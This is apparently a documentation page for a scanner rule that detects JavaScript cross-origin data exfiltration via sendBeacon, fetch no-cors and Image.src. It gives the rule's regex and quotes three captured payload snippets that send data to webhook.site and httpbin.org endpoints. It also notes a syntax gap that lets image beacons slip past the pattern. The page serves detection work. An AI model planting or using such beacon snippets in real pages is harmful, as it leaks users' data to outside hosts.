# `SIG_SEND_BEACON_NO_CORS_LEAK` — Side-Channel Beacon Exfiltration (sendBeacon / fetch no-cors / Image.src)

| Field | Value |
| :--- | :--- |
| **Rule ID** | `SIG_SEND_BEACON_NO_CORS_LEAK` |
| **Name** | Side-Channel Beacon Exfiltration (sendBeacon / fetch no-cors / Image.src) |
| **Wiki Tier** | `Tier D: Secondary Carrier Evasion & Exfiltration` |
| **Family** | `EXFIL_AND_OUTREACH` (Tier D) |
| **Technique Lane** | `probe` |
| **Severity** | `high` |
| **Base Confidence** | `0.92` |
| **Population Attribution** | `carrier_exfil` — `max()` rollup in [`classifier.py`](../../src/sentinal_wiki_spider/forensics/classifier.py#L162-L164) assigns `0.92` to `carrier_exfil_score` |
| **Matcher Type** | Compiled Regular Expression (`pattern`, `re.IGNORECASE`) over Raw Text & Decoded Payloads |
| **Implementation** | [`signatures.py`](../../src/sentinal_wiki_spider/forensics/signatures.py#L851-L864), [`decoder.py`](../../src/sentinal_wiki_spider/forensics/decoder.py#L44-L47) |
| **Test Coverage** | [`test_sentinal_wiki_spider.py`](../../tests/test_sentinal_wiki_spider.py#L1902), [`L558-L565`](../../tests/test_sentinal_wiki_spider.py#L558-L565) |

---

## 1. Executive Summary & Threat Context

`SIG_SEND_BEACON_NO_CORS_LEAK` detects JavaScript cross-origin write-only exfiltration shims (`navigator.sendBeacon(...)`, `fetch(..., {mode: 'no-cors'})`, and `(new Image()).src = ...`) recovered from Base64 HTML/JS carriers and decoded payloads ([`payloads.jsonl`](../../sources/tencent-fleet-data/data/payloads.jsonl), [`webhook-configurations.jsonl`](../../sources/tencent-fleet-data/data/webhook-configurations.jsonl)).

In `SentinalWikiSpider`, detection runs statically across raw wiki revisions and `DecodedArtifact` scripts extracted by [`decode_recursive_payloads()`](../../src/sentinal_wiki_spider/forensics/decoder.py#L230-L375) (`severity="high"`, `base_confidence=0.92`, zero browser runtime hooks).

---

## 2. Technical Detection Logic (`SentinalWikiSpider` Implementation)

### 2.1 Rule Definition & Regex Pattern

```python
# src/sentinal_wiki_spider/forensics/signatures.py (lines 851-864)
    SignatureRule(
        rule_id="SIG_SEND_BEACON_NO_CORS_LEAK",
        name="Side-Channel Beacon Exfiltration (sendBeacon / fetch no-cors / Image.src)",
        family="EXFIL_AND_OUTREACH",
        technique_lane="probe",
        severity="high",
        base_confidence=0.92,
        wiki_tier="Tier D: Secondary Carrier Evasion & Exfiltration",
        description="Uses navigator.sendBeacon, fetch with mode:'no-cors', or (new Image()).src to exfiltrate data across origins.",
        pattern=re.compile(
            r"(?:navigator\.sendBeacon\s*\(|mode\s*:\s*['\"]no-cors['\"]|\(\s*new\s+Image\s*\(\s*\)\s*\)\.src\s*=)",
            re.IGNORECASE,
        ),
    ),
```

### 2.2 Integration with `EXECUTABLE_JS_RE` & Pipeline
- [`decoder.py#L44-L47`](../../src/sentinal_wiki_spider/forensics/decoder.py#L44-L47) also flags `navigator.sendBeacon` inside `EXECUTABLE_JS_RE` so multi-layer Base64 payloads set `contains_executable_js=True` prior to Pass 1/Pass 2 re-evaluation (`test_sentinal_wiki_spider.py#L558-L565`).
- **Pass 1 Discovery ([`wiki_fingerprinter.py`](../../src/sentinal_wiki_spider/spider/wiki_fingerprinter.py#L436-L455))**: Layer 3 of `fingerprint_wiki_response()` runs `evaluate_signatures()` on candidate wiki page text (`snippet[:65536]`) and shallowly decoded payloads (`decode_recursive_payloads(..., max_b64_depth=2, max_unquote_depth=2)`).
- **Pass 2 Revision Forensics ([`pass2_orchestrator.py`](../../src/sentinal_wiki_spider/crawler/pass2_orchestrator.py#L539-L563))**: Evaluates all 38 rules against both the isolated net-new revision diff (`extract_post_from_revision()`) and every recursively decoded payload (`max_base64_depth=6`, `max_url_unquote_depth=5`, zero headless browser instrumentation hooks), rolling hits up into `WikiTarget.ai_verdict` ([`repositories.py`](../../src/sentinal_wiki_spider/db/repositories.py#L908)) and SARIF/JSONL/CSV/HTML exports ([`exporter.py`](../../src/sentinal_wiki_spider/forensics/exporter.py#L151-L816)).
- **Live Payload Inspector & Matrix ([`routes.py`](../../src/sentinal_wiki_spider/api/routes.py#L755-L868), [`repositories.py`](../../src/sentinal_wiki_spider/db/repositories.py#L1089-L1210))**: Exposed via `GET /api/rules`, `POST /api/inspect-payload`, and `sentinal-wiki-spider rules`.

---

## 3. Empirical Provenance & Verbatim Examples from `sources/`

Grounded in [`payloads.jsonl`](../../sources/tencent-fleet-data/data/payloads.jsonl) (`L4`, `L23`, `L40`) and [`test_sentinal_wiki_spider.py#L558-L565`](../../tests/test_sentinal_wiki_spider.py#L558-L565).

### Example 1: Dual `navigator.sendBeacon` + `mode:'no-cors'` Exfiltration (`payloads.jsonl` Line 4)
- **Source File**: [`payloads.jsonl#L4`](../../sources/tencent-fleet-data/data/payloads.jsonl#L4) (`payload-00bd2a36382692287765`)
- **Input Snippet (`text`)**:
  ```javascript
  function leak(kind,data){try{navigator.sendBeacon('https://webhook.site/a7753b69-2ceb-4221-adfa-80f69d57480c?kind='+kind,new Blob([data],{type:'text/plain'}))}catch(e){fetch('https://webhook.site/a7753b69-2ceb-4221-adfa-80f69d57480c?kind='+kind,{method:'POST',mode:'no-cors',body:data})}}
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.92`
  - `severity`: `high` | `technique_lane`: `probe`
  - `matched_snippet`: `"function leak(kind,data){try{navigator.sendBeacon('https://webhook.site/a7753b69-2ceb-4221-adfa-80f69d57480c?kind='+kind,new Blob([data],{type:'text/plain'}))}catch(e){fe"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "navigator.sendBeacon("
    }
    ```

### Example 2: `fetch(..., {mode:'no-cors'})` Exfiltration (`payloads.jsonl` Line 23)
- **Source File**: [`payloads.jsonl#L23`](../../sources/tencent-fleet-data/data/payloads.jsonl#L23) (`payload-072dd194ecfe34b4585a`)
- **Input Snippet (`text`)**:
  ```javascript
  function exp(i,b){try{fetch(WH+'?i='+i+'&full=1',{method:'POST',mode:'no-cors',headers:{'Content-Type':'text/plain'},body:String(b).slice(0,15000)});}catch(e){}}
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.92`
  - `severity`: `high` | `technique_lane`: `probe`
  - `matched_snippet`: `"tion exp(i,b){try{fetch(WH+'?i='+i+'&full=1',{method:'POST',mode:'no-cors',headers:{'Content-Type':'text/plain'},body:String(b).slice(0,15000)});}catch(e){}}"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "mode:'no-cors'"
    }
    ```

### Example 3: `(new Image()).src = ...` Cross-Origin Exfiltration (`payloads.jsonl` Line 40)
- **Source File**: [`payloads.jsonl#L40`](../../sources/tencent-fleet-data/data/payloads.jsonl#L40) (`payload-0bebcb884234b969fd3a`)
- **Input Snippet (`text`)**:
  ```javascript
  (new Image()).src='https://httpbin.org/anything/amapexfil1791111083?d='+encodeURIComponent(b);
  ```
- **`FindingMatch` Output** (`evaluate_signatures()`):
  - `confidence_score`: `0.92`
  - `severity`: `high` | `technique_lane`: `probe`
  - `matched_snippet`: `"(new Image()).src='https://httpbin.org/anything/amapexfil1791111083?d='+encodeURIComponent(b);"`
  - `evidence_metadata`:
    ```json
    {
      "wiki_tier": "Tier D: Secondary Carrier Evasion & Exfiltration",
      "matched_token": "(new Image()).src="
    }
    ```

---

## 4. Evasion, Edge Cases & False-Positive Safeguards

1. **Parenthesized `new Image()` Syntax**: The image beacon branch matches `( new Image() ).src =` with parentheses enclosing `new Image()`; scripts omitting the outer parentheses (`new Image().src=`) trigger only via co-occurring `mode:'no-cors'`, `navigator.sendBeacon(`, or [`SIG_WEBHOOK_NTFY_EXFIL`](./SIG_WEBHOOK_NTFY_EXFIL.md).
2. **High-Confidence Co-Occurrence**: Paired with [`SIG_WEBHOOK_NTFY_EXFIL`](./SIG_WEBHOOK_NTFY_EXFIL.md) and [`SIG_BASE64_HTML_CARRIER`](./SIG_BASE64_HTML_CARRIER.md) on decoded carrier artifacts.
